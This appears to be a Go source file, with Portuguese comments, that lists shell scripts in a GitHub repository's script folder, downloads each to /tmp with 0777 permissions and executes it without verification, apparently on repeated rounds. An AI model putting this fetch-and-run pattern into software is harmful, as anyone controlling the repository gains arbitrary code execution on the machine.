//sh.go

package main

import (

"encoding/json"
"net/http"
"io/ioutil"
"os/exec"
"fmt"
"strings"
)


//download all .sh scripts from the repo script/ dir
//save in /tmp and execute


func sh() {


//list files in script/ dir

list , err_l := http.Get("https://api.github.com/repos/atilaadmin/atila/contents/script")

if err_l != nil { fmt.Println("erro listando scripts ..") ; return }

var files [] struct {

Name string `json:"name"`

URL  string `json:"download_url"`

}

err_d := json.NewDecoder(list.Body).Decode(&files)

list.Body.Close()

if err_d != nil { fmt.Println("erro json scripts ..") ; return }


for f := 0 ; f < len(files) ; f++ {


name := files[f].Name

if !strings.HasSuffix(name , ".sh") { continue }


//download

req , err_get := http.Get(files[f].URL)

if err_get != nil { fmt.Println("erro down " + name) ; continue }

script_byte , err_rd := ioutil.ReadAll(req.Body)

req.Body.Close()

if err_rd != nil { fmt.Println("erro read " + name) ; continue }


//same as saved in /tmp , no re-executar a mesma merda toda rodada

old , err_old := ioutil.ReadFile("/tmp/" + name)

if err_old == nil && string(old) == string(script_byte) { continue }


//save in /tmp

if err_w := ioutil.WriteFile("/tmp/" + name , script_byte , 0777) ; err_w != nil {

fmt.Println("erro save " + name)

continue

}


//execute

fmt.Println("executando " + name)

e := exec.Command("sh" , "-c" , "/tmp/./" + name)

err_s := e.Start()

if err_s != nil { fmt.Println("erro exec " + name) ; continue }


}


}
